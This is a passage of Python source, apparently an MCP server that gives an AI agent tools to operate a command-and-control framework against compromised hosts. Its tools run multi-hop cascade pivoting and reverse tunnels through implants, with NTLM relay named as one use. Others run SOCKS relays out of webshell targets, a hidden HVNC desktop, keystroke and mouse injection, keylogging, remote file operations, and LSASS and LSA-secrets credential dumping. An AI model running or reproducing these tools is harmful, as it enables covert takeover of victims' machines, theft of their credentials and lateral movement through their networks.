    egress = str(data.get("egressUid") or uid).strip()
    lines = [f"出口 UID: {egress}", f"跳数: {hops or 1}", f"路由链: {chain or '（单跳，无 ParentUid）'}"]
    hop_list = data.get("hops") or []
    if isinstance(hop_list, list) and hop_list:
        lines.append("逐跳:")
        for i, h in enumerate(hop_list, 1):
            if isinstance(h, dict):
                lines.append(f"  {i}. {h.get('UID', '?')} @ {h.get('IP') or '—'}")
    return "\n".join(lines)


@mcp.tool()
async def easyshell_set_topology_parent(uid: str, parent_uid: str = "") -> str:
    """设置植入体上级 ParentUid（Stowaway 式 parent/child，多跳 HOP 拓扑）。

    Args:
        uid: 当前植入体 UID（可传前缀）
        parent_uid: 上级植入体 UID；留空清除上级，改回自动推断
    """
    api = _get_api()
    uid = await _op_uid(api, uid.strip())
    parent = parent_uid.strip()
    if parent:
        parent = await _op_uid(api, parent)
    if parent == uid:
        return "不能将自身设为上级"
    resp = await api.post("client/topology/parent", json_body={"uid": uid, "ParentUid": parent})
    if not _ok(resp):
        return f"设置失败: {_err(resp)}"
    data = resp.get("data") or {}
    chain = str(data.get("routeChain") or "").strip() if isinstance(data, dict) else ""
    parent_show = parent or "（已清除，自动推断）"
    lines = [f"已设置 {uid[:10]}… 的上级 → {parent_show}"]
    if chain:
        lines.append(f"推断路由: {chain}")
    return "\n".join(lines)


@mcp.tool()
async def easyshell_start_backward_tunnel(
    uid: str,
    listen_addr: str,
    local_addr: str,
    mirror_port: int = 0,
    force: bool = True,
    purpose: str = "",
) -> str:
    """创建反向映射隧道（植入体监听 → TeamServer LocalAddr 桥接）。

    适用：目标只能访问植入体 IP 时的 NTLM Relay、回连等场景。

    Args:
        uid: 出口植入体 UID
        listen_addr: 植入体侧监听，如 :8080 或 0.0.0.0:445
        local_addr: TeamServer 桥接目标，如 127.0.0.1:7000
        mirror_port: TeamServer 可选镜像端口，0=不镜像
        force: 同 uid 已有隧道时先关闭
        purpose: 这条隧道的用途，会显示在控制台隧道表里；不填会由服务端补默认说明
    """
    api = _get_api()
    uid = await _op_uid(api, uid.strip())
    if force:
        lst = await api.get("socks5/list", params={"uid": uid, "page": 1, "page_size": 50})
        if _ok(lst):
            for t in (lst.get("data") or {}).get("list") or []:
                p = str(t.get("Socks5port", ""))
                u = t.get("UserName") or ""
                pw = t.get("Password") or ""
                await api.post("socks5/close", json_body={"uid": uid, "Socks5port": p, "UserName": u, "Password": pw})
                await api.post("socks5/delete", json_body={"uid": uid, "Socks5port": p, "UserName": u, "Password": pw})
    body: dict = {
        "uid": uid,
        "Socks5port": str(mirror_port) if mirror_port > 0 else "",
        "UserName": "",
        "Password": "",
        "Type": "backward",
        "TargetAddr": listen_addr.strip(),
        "LocalAddr": local_addr.strip(),
        **_tunnel_remark(purpose),
    }
    resp = await api.post("socks5/start", json_body=body)
    if not _ok(resp):
        return f"失败: {_err(resp)}"
    route_hint = _format_route_hint(await _fetch_tunnel_route(api, uid))
    mirror = f"\n镜像: 127.0.0.1:{mirror_port}" if mirror_port > 0 else ""
    return (
        f"反向映射就绪:\n"
        f"  植入体监听: {listen_addr}\n"
        f"  TeamServer 桥接: {local_addr}{mirror}\n"
        f"{_tunnel_purpose_line(purpose)}\n"
        f"{route_hint}"
    )


# ============================================================
# 网站隧道（WebShell 侧中继）— 走宿主 REST，不经 webshell RPC
#   主机隧道 = 植入体侧 socks5/forward（easyshell_* 那套）
#   网站隧道 = 内嵌 WebShell 引擎在控制台开的中继端口，出口是 WebShell 目标
# ============================================================


def _site_tunnel_rows(data: Any) -> list[dict]:
    """`GET /tunnel/site` 的 data 可能是 list 或 {list:[...]/total}，两种都认。"""
    if isinstance(data, list):
        return [x for x in data if isinstance(x, dict)]
    if isinstance(data, dict):
        for key in ("list", "items", "rows", "tunnels"):
            rows = data.get(key)
            if isinstance(rows, list):
                return [x for x in rows if isinstance(x, dict)]
    return []


@mcp.tool()
async def site_tunnel_list(keyword: str = "", status: str = "") -> str:
    """列出「网站隧道」（WebShell 侧中继，`GET /tunnel/site`）。

    网站隧道与主机隧道的区别：主机隧道出口是植入体（socks5/forward），网站隧道出口是
    WebShell 目标，端口开在控制台本机。两者都带「用途/备注」，控制台隧道表可按用途区分。

    Args:
        keyword: 关键字过滤（目标/用途/监听地址，留空=全部）
        status: 状态过滤（如 running / stopped，留空=全部）

    Returns:
        隧道列表：id / 类型 / WebShell 目标 / 监听 / 状态 / 用途。
    """
    api = _get_api()
    params: dict[str, Any] = {}
    if keyword.strip():
        params["keyword"] = keyword.strip()
    if status.strip():
        params["status"] = status.strip()
    try:
        resp = await api.get("tunnel/site", params=params or None)
    except Exception as e:  # noqa: BLE001
        return f"查询失败 {api.base_url}: {e}"
    if not _ok(resp):
        return f"查询失败: {_err(resp)}"

    rows = _site_tunnel_rows(resp.get("data"))
    if not rows:
        return f"没有网站隧道（keyword={keyword or '全部'}, status={status or '全部'}）"
    lines = ["网站隧道 %d 条" % len(rows), "id | 类型 | WebShell目标 | 监听 | 状态 | 用途", "-" * 96]
    for row in rows:
        tid = row.get("id") or row.get("ID") or "?"
        mode = row.get("mode") or row.get("Mode") or "?"
        shell = row.get("shellId") or row.get("ShellId") or row.get("shellID") or "?"
        host = row.get("bindHost") or row.get("BindHost") or "127.0.0.1"
        port = row.get("bindPort") or row.get("BindPort") or 0
        state = row.get("status") or row.get("Status") or "?"
        remark = str(row.get("remark") or row.get("Remark") or row.get("purpose") or "").strip() or "未填写"
        lines.append("  %-10s | %-8s | %-14s | %s:%s | %-8s | %s" % (
            str(tid)[:10], str(mode)[:8], str(shell)[:14], host, port, str(state)[:8], remark,
        ))
    return _truncate("\n".join(lines))


@mcp.tool()
async def site_tunnel_start(
    shell_id: str,
    mode: str = "socks5",
    bind_host: str = "127.0.0.1",
    bind_port: int = 0,
    target: str = "",
    purpose: str = "",
) -> str:
    """创建网站隧道（`POST /tunnel/site/start`，出口是 WebShell 目标）。

    Args:
        shell_id: WebShell 目标 id（webshell_list_targets 的「目标id」）
        mode: socks5 | http（中继协议）
        bind_host: 控制台侧监听地址，默认 127.0.0.1
        bind_port: 控制台侧监听端口，0=服务端分配
        target: 可选：仅放行/指向的内网目标 host:port（留空=按 mode 默认语义）
        purpose: **必填**——这条隧道的用途，会显示在控制台隧道表里（如「打内网 OA」）。
            为空视为参数错误，直接本地拒绝，不向后端发请求

    Returns:
        隧道 id、监听地址与用途回显。
    """
    if not (purpose or "").strip():
        raise ValueError("参数错误：purpose（隧道用途/备注）不能为空 —— 控制台隧道表要靠它区分用途")
    if not (shell_id or "").strip():
        raise ValueError("参数错误：shell_id 不能为空（先 webshell_list_targets 取目标 id）")

    body: dict[str, Any] = {
        "shellId": shell_id.strip(),
        "mode": (mode or "socks5").strip(),
        "bindHost": (bind_host or "127.0.0.1").strip(),
        "bindPort": int(bind_port or 0),
        "remark": purpose.strip(),
    }
    if (target or "").strip():
        body["target"] = target.strip()

    api = _get_api()
    try:
        resp = await api.post("tunnel/site/start", json_body=body)
    except Exception as e:  # noqa: BLE001
        return f"创建失败 {api.base_url}: {e}"
    # 服务端两种外壳都存在：{"status":200,...} 与 {"code":200,...}。只认 status 会把
    # 「该 shell 已有 running 隧道（bind_port 被自动改到 31338）」这类成功响应当成失败。
    if not (_ok(resp) or resp.get("code") == 200):
        if str(resp.get("error") or "").find("invalid_bind_port") >= 0:
            return (
                "创建失败: invalid_bind_port（bind_port 不合法）—— 建议 bind_port=0 让服务端"
                "自动分配；固定端口时要确认控制台侧该端口空闲"
            )
        return f"创建失败: {_err(resp)}"

    data = resp.get("data") if isinstance(resp.get("data"), dict) else {}
    tid = data.get("id") or data.get("ID") or "?"
    listen = data.get("listenAddr") or f"{body['bindHost']}:{data.get('bindPort') or body['bindPort']}"
    return (
        f"网站隧道已创建\n"
        f"  id: {tid}\n  模式: {body['mode']}\n  监听: {listen}\n"
        f"  目标: {body['shellId']}" + (f"\n  放行: {body['target']}" if "target" in body else "") + "\n"
        f"  用途: {purpose.strip()}\n"
        f"  停止: site_tunnel_stop('{tid}')"
    )


@mcp.tool()
async def site_tunnel_stop(tunnel_id: str) -> str:
    """停止网站隧道（`POST /tunnel/site/stop`，body `{id}`）。

    Args:
        tunnel_id: 网站隧道 id（site_tunnel_list 里的 id）

    Returns:
        停止结果（失败时带后端 error 原文，隧道可保留在表里重试）。
    """
    key = (tunnel_id or "").strip()
    if not key:
        raise ValueError("参数错误：tunnel_id 不能为空（先 site_tunnel_list 取 id）")
    api = _get_api()
    try:
        resp = await api.post("tunnel/site/stop", json_body={"id": key})
    except Exception as e:  # noqa: BLE001
        return f"停止失败 {api.base_url}: {e}"
    if not _ok(resp):
        return f"停止失败: {_err(resp)}"
    return f"已停止网站隧道 {key}（隧道记录仍在表里，可用 DELETE /tunnel/site 删除）"


# ============================================================
# WebShell 工具族（原 MoreLian 能力，内嵌引擎，走同一 host 的 RPC 端点）
#   webshell_* 精选工具 + webshell_rpc 逃生口；
#   注册在 easyshell_* 之后，命名不与既有工具冲突（skill 文档引用的 easyshell_* 不变）。
# ============================================================
# ============================================================
# 级联（cascade）专项工具：多级级联建桥 + 端到端自检
#
#   easyshell_cascade_bridge  —— 在父机上创建/复用「级联上线桥」（relay-address）
#   easyshell_cascade_verify  —— 建隧道→探测→清理，一条命令验收级联链路
#
# 多级级联做法（每级走同一段逻辑）：
#   第1级: cascade_bridge(uid=父机) → 得到 tcp://IP:10800
#   第2级: 用上面的 address 作为 outboundProxy 生成子机；上线后 cascade_bridge(uid=第2级)
#   第3级: 用第2级返回的 address 生成第3级子机 …… 逐级重复，N 级同理。
# ============================================================


@mcp.tool()
async def easyshell_cascade_bridge(
    uid: str,
    port: int = 10800,
    listener: str = "tcp",
    ip: str = "",
    force_new: bool = False,
) -> str:
    """在指定主机上创建/复用「级联上线桥」，返回子机应使用的出口地址。

    多级级联：对第 1 级建桥 → 用返回的 address 作为第 2 级子机的 outboundProxy
    → 第 2 级上线后再对它建桥 → 第 3 级子机用第 2 级返回的 address，逐级重复。

    Args:
        uid: 作为「父机」的主机 UID（级联链上一跳）
        port: 桥上监听端口（默认 10800）
        listener: 子机将使用的协议/监听地址（默认 tcp；也可传 tcp://1.2.3.4:8080 指定地址）
        ip: 多网卡时手动指定中继网段 IP（空=自动：手动级联IP>内网IP>外网IP）
        force_new: True 强制新建桥（不复用已有桥）
    """
    api = _get_api()
    uid = await _op_uid(api, uid.strip())
    body = {
        "uid": uid,
        "listener": (listener or "tcp").strip(),
        "port": str(port or 10800),
        "preview": False,
        "forceNew": bool(force_new),
    }
    if ip.strip():
        body["ip"] = ip.strip()
    resp = await api.post("client/relay-address", json_body=body)
    if not _ok(resp):
        return f"级联桥创建失败: {_err(resp)}"
    data = resp.get("data") or {}
    address = str(data.get("address") or "")
    if not address:
        return f"级联桥创建失败（无地址返回）: {str(data)[:200]}"
    lines = [
        f"级联桥{'复用' if data.get('reuse') else '新建'}: {address}",
        f"父机 uid: {uid[:12]}",
        f"桥监听: {data.get('listenerType')}://{data.get('ip')}:{data.get('listenerPort')}",
    ]
    segs = data.get("segments") or []
    if isinstance(segs, list) and segs:
        lines.append("可选出口段: " + ", ".join(
            f"{s.get('ip')}({s.get('source')})" for s in segs if isinstance(s, dict)))
    lines.append(
        "下一步：生成子机时 listener 填 TeamServer 的 C2 地址、outboundProxy 填上面的 address；"
        "子机上线后若要再接一级，对它再调本工具。")
    return "\n".join(lines)


@mcp.tool()
async def easyshell_cascade_verify(
    uid: str,
    target: str = "127.0.0.1:80",
    port: int = 0,
    keep: bool = False,
) -> str:
    """级联链路端到端自检：建 SOCKS5 隧道 → 经隧道探测目标 → 默认自动清理。

    Args:
        uid: 待验证的出口主机 UID（级联场景填子机 UID）
        target: 探测目标 host:port（默认 127.0.0.1:80）
        port: 隧道端口，0=自动选空闲端口
        keep: True 保留隧道（便于随后手工 curl / 挂代理池）
    """
    api = _get_api()
    uid = await _op_uid(api, uid.strip())
    if port <= 0:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.bind(("127.0.0.1", 0))
        port = s.getsockname()[1]
        s.close()
    resp = await api.post("socks5/start", json_body={
        "uid": uid, "Socks5port": str(port), "Type": "socks5",
        **_tunnel_remark("cascade-verify"),
    })
    if not _ok(resp):
        return f"建隧道失败: {_err(resp)}"

    route_hint = _format_route_hint(await _fetch_tunnel_route(api, uid))
    probe = await easyshell_tunnel_probe(uid=uid, port=port, target=target)
    passed = ("不通" not in probe) and ("失败" not in probe)

    if not keep:
        await api.post("socks5/close", json_body={"uid": uid, "Socks5port": str(port)})
        await api.post("socks5/delete", json_body={"uid": uid, "Socks5port": str(port)})

    tail = ("（隧道已清理）" if not keep
            else f"（隧道保留: curl --socks5 127.0.0.1:{port} http://{target}）")
    return "\n".join([
        f"级联链路验证: {'通过' if passed else '失败'}  出口={uid[:12]}  目标={target}",
        probe.strip(),
        route_hint,
        tail,
    ])


@mcp.tool()
async def easyshell_hvnc(uid: str, action: str = "status", app: str = "") -> str:
    """HVNC 隐藏桌面：在不打扰用户当前会话的前提下操作其桌面。

    Args:
        uid: 植入体 UID
        action: status=查看状态 | launch=启动隐藏桌面 | start_app=在其中启动程序 | stop=停止
        app: action=start_app 时要启动的程序，如 explorer.exe / cmd.exe
    """
    api = _get_api()
    uid = await _op_uid(api, uid.strip())
    act = (action or "status").strip().lower()
    if act == "status":
        resp = await api.get("client/hvnc/config", params={"uid": uid})
    elif act == "launch":
        resp = await api.post("client/hvnc/launch", json_body={"uid": uid})
    elif act == "start_app":
        if not app.strip():
            return "action=start_app 需要 app（如 explorer.exe）"
        resp = await api.post("client/hvnc/start-app", json_body={"uid": uid, "app": app.strip()})
    elif act == "stop":
        resp = await api.post("client/hvnc/stop", json_body={"uid": uid})
    else:
        return f"未知 action: {action}（status/launch/start_app/stop）"
    if not _ok(resp):
        return f"HVNC {act} 失败: {_err(resp)}"
    return f"HVNC {act} ok: {json.dumps(resp.get('data'), ensure_ascii=False)[:600]}"


@mcp.tool()
async def easyshell_screen_input(
    uid: str,
    action: str,
    x: int = 0,
    y: int = 0,
    text: str = "",
    key: str = "",
    wheel_delta: int = 0,
) -> str:
    """向植入体桌面注入鼠标/键盘事件（配合 easyshell_screen_capture 使用）。

    Args:
        uid: 植入体 UID
        action: move | click | doubleclick | rightclick | wheel | key | text
        x / y: 屏幕坐标（move/click 等）
        text: action=text 时输入的文本
        key: action=key 时的按键名（如 enter / tab / esc / f5）
        wheel_delta: action=wheel 时的滚动量（正负表示方向）
    """
    api = _get_api()
    uid = await _op_uid(api, uid.strip())
    body = {"uid": uid, "action": action.strip(), "x": int(x), "y": int(y)}
    if text:
        body["text"] = text
    if key:
        body["key"] = key
    if wheel_delta:
        body["wheelDelta"] = int(wheel_delta)
    resp = await api.post("client/screen/input", json_body=body)
    if not _ok(resp):
        return f"输入注入失败: {_err(resp)}"
    return f"已注入 {action}（x={x} y={y}）"


@mcp.tool()
async def easyshell_screen_keylog(
    uid: str,
    action: str = "status",
    flush_sec: int = 0,
    tail: int = 200,
) -> str:
    """键盘记录：查看/启停植入体上的按键采集。

    Args:
        uid: 植入体 UID
        action: status=读取当前记录 | start=开始采集 | stop=停止采集 | flush=立即落盘
        flush_sec: action=start 时每隔多少秒落盘一次（0=服务端默认）
        tail: 返回末尾多少条记录
    """
    api = _get_api()
    uid = await _op_uid(api, uid.strip())
    body = {"uid": uid, "action": (action or "status").strip().lower(), "tail": int(tail)}
    if flush_sec:
        body["flushSec"] = int(flush_sec)
    resp = await api.post("client/screen/keylog", json_body=body)
    if not _ok(resp):
        return f"键盘记录操作失败: {_err(resp)}"
    return f"keylog {body['action']} ok: {json.dumps(resp.get('data'), ensure_ascii=False)[:1200]}"


@mcp.tool()
async def easyshell_file_op(
    uid: str,
    action: str,
    path: str,
    target: str = "",
    refresh_path: str = "",
) -> str:
    """文件批量操作（走 v2 /client/file/batch，一条请求一个 op）。

    旧的 /client/file/{copy,mkdir,rename} 已下线（410 file_api_gone），必须走本接口。

    Args:
        uid: 植入体 UID
        action: mkdir=建目录 | rename=改名/移动 | copy=复制 | delete=删除 | touch=改时间戳
        path: 源路径（相对目标系统的完整路径，Windows 用正斜杠）
        target: action=rename/copy 时的目标路径
        refresh_path: 操作后顺带刷新的目录（省一次 /file/list）
    """
    api = _get_api()
    uid = await _op_uid(api, uid.strip())
    act = (action or "").strip().lower()
    if act not in ("mkdir", "rename", "move", "copy", "delete", "rm", "touch", "stamp"):
        return f"不支持的 action: {action}（mkdir/rename/copy/delete/touch）"
    op = {"op": act, "path": path}
    if act in ("rename", "move", "copy") and target.strip():
        op["target"] = target.strip()
    body = {"uid": uid, "ops": [op]}
    if refresh_path.strip():
        body["refreshPath"] = refresh_path.strip()
    resp = await api.post("client/file/batch", json_body=body, timeout=120)
    if not _ok(resp):
        return f"文件操作失败({act}): {_err(resp)}"
    return f"文件操作 {act} 已下发: {path}" + (f" -> {target}" if op.get("target") else "")


@mcp.tool()
async def easyshell_download_control(uid: str, action: str, file_path: str = "") -> str:
    """控制下载任务：暂停 / 恢复 / 取消 / 删除记录。

    Args:
        uid: 植入体 UID
        action: pause | resume | cancel | delete
        file_path: 目标文件在植入体上的路径（delete 时可留空表示已完成的都清）
    """
    api = _get_api()
    uid = await _op_uid(api, uid.strip())
    act = (action or "").strip().lower()
    if act not in ("pause", "resume", "cancel", "delete"):
        return f"不支持的 action: {action}（pause/resume/cancel/delete）"
    body = {"uid": uid}
    if file_path.strip():
        body["filePath"] = file_path.strip()
    resp = await api.post(f"client/downloads/{act}", json_body=body)
    if not _ok(resp):
        return f"下载控制失败({act}): {_err(resp)}"
    return f"下载任务已 {act}: {file_path or '(全部匹配项)'}"


@mcp.tool()
async def easyshell_set_relay_ip(uid: str, relay_ip: str) -> str:
    """手动指定级联中继 IP（多网卡/多网段时用于决定子机回连走哪个地址）。

    Args:
        uid: 作为父机的主机 UID
        relay_ip: 子机应连接的中继网段 IP；空字符串表示恢复自动推断
    """
    api = _get_api()
    uid = await _op_uid(api, uid.strip())
    resp = await api.post("client/topology/relayip",
                          json_body={"uid": uid, "RelayIP": (relay_ip or "").strip()})
    if not _ok(resp):
        return f"设置中继 IP 失败: {_err(resp)}"
    return f"中继 IP 已设为 {relay_ip or '(自动推断)'}；后续 cascade_bridge 会用它"


@mcp.tool()
async def easyshell_extract_credentials(
    uid: str,
    action: str = "capabilities",
    mode: str = "session",
    system_path: str = "",
    security_path: str = "",
    keep_local: bool = False,
    hive_dir: str = "",
) -> str:
    """凭据主动提取：能力探测 / LSASS 提取 / LSA secrets / 离线解析 / 结果列表与下载。

    Args:
        uid: 植入体 UID
        action: capabilities=探测解析器与通道 | lsass=对目标提取 LSASS |
            lsa_secrets=提取 LSA secrets | offline=解析服务端已有 hive |
            records=查看提取记录 | dumps=列出 dump 文件 | dump_download=下载 dump
        mode: action=lsass/lsa_secrets 时 session（对目标下发）| offline（解析已有 hive）
        system_path / security_path: action=offline 时的 hive 路径（留空自动在 Downloads/<uid> 找）
        keep_local: 是否保留服务端 hive 副本（默认清理）
        hive_dir: 会话导出时目标侧落盘目录（默认 %TEMP%<rand>）
    """
    api = _get_api()
    uid = await _op_uid(api, uid.strip())
    act = (action or "capabilities").strip().lower()

    if act == "capabilities":
        resp = await api.get("credential/capabilities", params={"uid": uid})
    elif act == "records":
        resp = await api.get("credential/extract/records", params={"uid": uid})
    elif act == "dumps":
        resp = await api.get("credentials/dumps", params={"uid": uid})
    elif act == "dump_download":
        resp = await api.post("credentials/dumps/download",
                              json_body={"uid": uid, "systemPath": system_path,
                                         "securityPath": security_path})
    elif act in ("lsass", "lsa_secrets", "offline"):
        path = {"lsass": "credential/lsass/extract", "lsa_secrets": "credential/lsa-secrets",
                "offline": "credential/lsa-secrets"}[act]
        body = {"uid": uid, "mode": ("offline" if act == "offline" else (mode or "session")),
                "keepLocal": bool(keep_local)}
        if system_path.strip():
            body["systemPath"] = system_path.strip()
        if security_path.strip():
            body["securityPath"] = security_path.strip()
        if hive_dir.strip():
            body["hiveDir"] = hive_dir.strip()
        resp = await api.post(path, json_body=body, timeout=300)
    else:
        return f"未知 action: {action}"

    if not _ok(resp):
        return f"凭据提取失败({act}): {_err(resp)}"
    return f"凭据 {act} ok: {json.dumps(resp.get('data'), ensure_ascii=False)[:1500]}"


register_webshell_tools(mcp, api_factory=_get_ws_api)


if __name__ == "__main__":
    mcp.run()
